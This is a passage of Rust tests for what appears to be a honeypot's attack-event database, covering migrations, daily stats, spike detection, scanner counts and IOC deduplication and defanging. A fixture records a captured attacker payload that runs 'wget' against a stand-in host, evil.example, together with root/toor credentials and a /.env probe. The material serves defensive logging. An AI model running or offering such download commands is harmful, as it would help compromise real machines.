            "CREATE TABLE stats_daily (day_bucket INTEGER PRIMARY KEY, total_requests INTEGER NOT NULL DEFAULT 0, country_counts TEXT, service_counts TEXT, path_counts TEXT, credential_counts TEXT, location_counts TEXT, total_bytes INTEGER DEFAULT 0, ip_request_counts TEXT, ip_bytes_counts TEXT)"
        ).execute(&db.pool).await.unwrap();

        // Run migrations twice to verify idempotency
        db.run_migrations().await.unwrap();
        db.run_migrations().await.unwrap();

        let req_cols: Vec<(i64, String, String, i64, Option<String>, i64)> =
            sqlx::query_as("PRAGMA table_info(requests)")
                .fetch_all(&db.pool)
                .await
                .unwrap();
        for col in ["asn", "asn_org", "tags", "is_scanner"] {
            assert!(req_cols.iter().any(|(_, name, _, _, _, _)| name == col));
        }

        let _ = std::fs::remove_file(&path);
        let _ = std::fs::remove_file(format!("{}-wal", path.display()));
        let _ = std::fs::remove_file(format!("{}-shm", path.display()));
    }

    #[tokio::test]
    async fn test_hybrid_stats_timeseries_spikes_and_intelligence() {
        let tmp = setup_temp_db().await;
        let db = &tmp.db;

        let now = Utc::now();
        let today_start = utc_today_start(now);
        let yesterday = today_start - DAY_MS;

        let mut ev_old = AttackEvent::new("5.5.5.5".into(), "ssh".into(), 22, "SSH login".into())
            .with_credentials("root".into(), "toor".into())
            .with_payload(b"uname -a\nwget http://evil.example/a.sh".to_vec())
            .with_user_agent("SSH-2.0-libssh".into())
            .with_tag("ssh-bruteforce")
            .with_iocs(vec![IocItem {
                ioc_type: "url".into(),
                value: "http://evil.example/a.sh".into(),
                context: None,
            }]);
        ev_old.timestamp = DateTime::from_timestamp_millis(yesterday + 3600_000).unwrap();
        ev_old.asn = Some(14061);
        ev_old.asn_org = Some("DigitalOcean, LLC".into());

        let ev_today = AttackEvent::new("6.6.6.6".into(), "http".into(), 80, "GET /.env".into())
            .with_tag("secret-probe")
            .with_tag("canary-triggered")
            .with_iocs(vec![IocItem {
                ioc_type: "url".into(),
                value: "http://evil.example/a.sh".into(),
                context: None,
            }]);

        db.batch_insert_events(&[ev_old, ev_today]).await.unwrap();
        db.aggregate_day(yesterday).await.unwrap();

        let stats_7d = db.get_stats_hybrid(168).await.unwrap();
        assert_eq!(stats_7d.total, 2, "must include yesterday rollup + today live");

        let intel = db.get_intelligence(168).await.unwrap();
        assert!(intel.tags.iter().any(|t| t.name == "secret-probe"));
        assert!(intel.tags.iter().any(|t| t.name == "ssh-bruteforce"));
        assert!(intel.commands.iter().any(|c| c.name == "uname -a"));
        assert!(intel.asns.iter().any(|a| a.name.contains("14061")));
        assert_eq!(intel.recent_iocs.len(), 1, "duplicate IOC values must be deduplicated");
        assert_eq!(intel.recent_iocs[0].ip, "6.6.6.6", "must keep latest occurrence");
        assert!(intel.recent_iocs[0].defanged.starts_with("hxxp://"));

        // Spike detection unit check
        let mut pts = vec![10, 12, 9, 11, 100]
            .into_iter()
            .enumerate()
            .map(|(i, total)| TimeSeriesPoint {
                timestamp: i as i64,
                label: format!("{}", i),
                total,
                services: HashMap::new(),
                is_spike: false,
                baseline: 0.0,
                multiplier: 0.0,
                partial: false,
            })
            .collect::<Vec<_>>();
        let summary = annotate_spikes(&mut pts);
        assert_eq!(summary.count, 1);
        assert!(pts[4].is_spike);
        assert_eq!(summary.peak_total, 100);
    }

    #[tokio::test]
    async fn test_stats_bundle_24h_multiday_scanners_and_shared_today() {
        let tmp = setup_temp_db().await;
        let db = &tmp.db;

        let now = Utc::now();
        let today_start = utc_today_start(now);
        let yesterday = today_start - DAY_MS;

        let mut ev_yest = AttackEvent::new("10.0.0.1".into(), "ssh".into(), 22, "SSH".into())
            .with_geo("US".into(), 37.77, -122.41)
            .with_credentials("root".into(), "pass1".into())
            .with_request_size(500)
            .with_tag("scanner:shodan")
            .with_user_agent("Shodan/1.0".into());
        ev_yest.timestamp = DateTime::from_timestamp_millis(yesterday + 3_600_000).unwrap();
        ev_yest.is_scanner = true;

        let mut ev_today_1 = AttackEvent::new("10.0.0.2".into(), "http".into(), 80, "GET /wp-login.php".into())
            .with_geo("DE".into(), 52.52, 13.40)
            .with_request_size(1200)
            .with_tag("wp-probe")
            .with_user_agent("curl/8.0".into());
        ev_today_1.http_path = Some("/wp-login.php".into());
        ev_today_1.timestamp = DateTime::from_timestamp_millis(today_start + 60_000).unwrap();

        let mut ev_today_2 = AttackEvent::new("10.0.0.1".into(), "ssh".into(), 22, "SSH".into())
            .with_geo("US".into(), 37.77, -122.41)
            .with_credentials("root".into(), "pass1".into())
            .with_request_size(300)
            .with_tag("scanner:censys")
            .with_user_agent("CensysInspect/1.1".into());
        ev_today_2.is_scanner = true;
        ev_today_2.timestamp = now;

        db.batch_insert_events(&[ev_yest, ev_today_1, ev_today_2])
            .await
            .unwrap();
        db.aggregate_day(yesterday).await.unwrap();

        // Verify scanner_requests persisted in stats_daily
        let (stored_scanners,): (i64,) =
            sqlx::query_as("SELECT scanner_requests FROM stats_daily WHERE day_bucket = ?")
                .bind(yesterday)
                .fetch_one(&db.pool)
                .await
                .unwrap();
        assert_eq!(stored_scanners, 1);

        // Multi-day bundle (7D) using direct scan AND shared today_live reuse must match identically
        let direct_7d = db.get_stats_bundle(168).await.unwrap();
        let today_live = db.scan_today_live().await.unwrap();
        let shared_7d = db
            .get_stats_bundle_with_today(168, Some(&today_live))
            .await
            .unwrap();

        assert_eq!(direct_7d.stats.total, 3);
        assert_eq!(shared_7d.stats.total, 3);
        assert_eq!(direct_7d.total_bytes, 2000);
        assert_eq!(shared_7d.total_bytes, 2000);
        assert_eq!(direct_7d.intelligence.scanner_requests, 2);
        assert_eq!(shared_7d.intelligence.scanner_requests, 2);
        assert_eq!(direct_7d.countries.len(), 2);
        assert_eq!(direct_7d.locations.len(), 2);
        assert_eq!(direct_7d.top_ips_requests[0].ip, "10.0.0.1");
        assert_eq!(direct_7d.top_ips_requests[0].count, 2);
        assert_eq!(direct_7d.top_ips_bandwidth[0].ip, "10.0.0.2");
        assert_eq!(direct_7d.top_ips_bandwidth[0].count, 1200);
        assert_eq!(direct_7d.stats.paths[0].path, "/wp-login.php");
        assert_eq!(direct_7d.stats.credentials[0].count, 2);
        assert_eq!(direct_7d.timeseries.granularity, "day");
        assert!(direct_7d.timeseries.points.last().unwrap().partial);

        // 24H bundle has hourly granularity and includes today's live events
        let bundle_24h = db.get_stats_bundle(24).await.unwrap();
        assert_eq!(bundle_24h.timeseries.granularity, "hour");
        assert_eq!(bundle_24h.timeseries.points.len(), 24);
        assert!(bundle_24h.stats.total >= 2);
        assert!(bundle_24h.intelligence.scanner_requests >= 1);
    }

    #[tokio::test]
    async fn test_stats_pool_is_read_only_and_concurrent_with_writes() {
        let tmp = setup_temp_db().await;
        let db = &tmp.db;

        // stats_pool must reject writes because PRAGMA query_only = ON
        let write_attempt = sqlx::query(
            "INSERT INTO requests (timestamp, ip, service) VALUES (1, '1.1.1.1', 'ssh')",
        )
        .execute(&db.stats_pool)
        .await;
        assert!(
            write_attempt.is_err(),
            "stats_pool must enforce read-only query_only=ON"
        );

        // Concurrent writes on fast pool + bundle reads on stats_pool must succeed cleanly
        let db_w = db.clone();
        let db_r = db.clone();
        let (w_res, r_res) = tokio::join!(
            async move {
                for i in 0..10 {
                    let ev = AttackEvent::new(
                        format!("192.0.2.{}", i),
                        "ssh".into(),
                        22,
                        "SSH".into(),
                    );
                    db_w.batch_insert_events(&[ev]).await.unwrap();
                }
            },
            async move {
                for _ in 0..10 {
                    let _ = db_r.get_stats_bundle(720).await.unwrap();
                    let _ = db_r.get_recent_events(5).await.unwrap();
                }
            }
        );
        let _ = (w_res, r_res);
        assert_eq!(db.get_total_count().await.unwrap(), 10);
    }
}
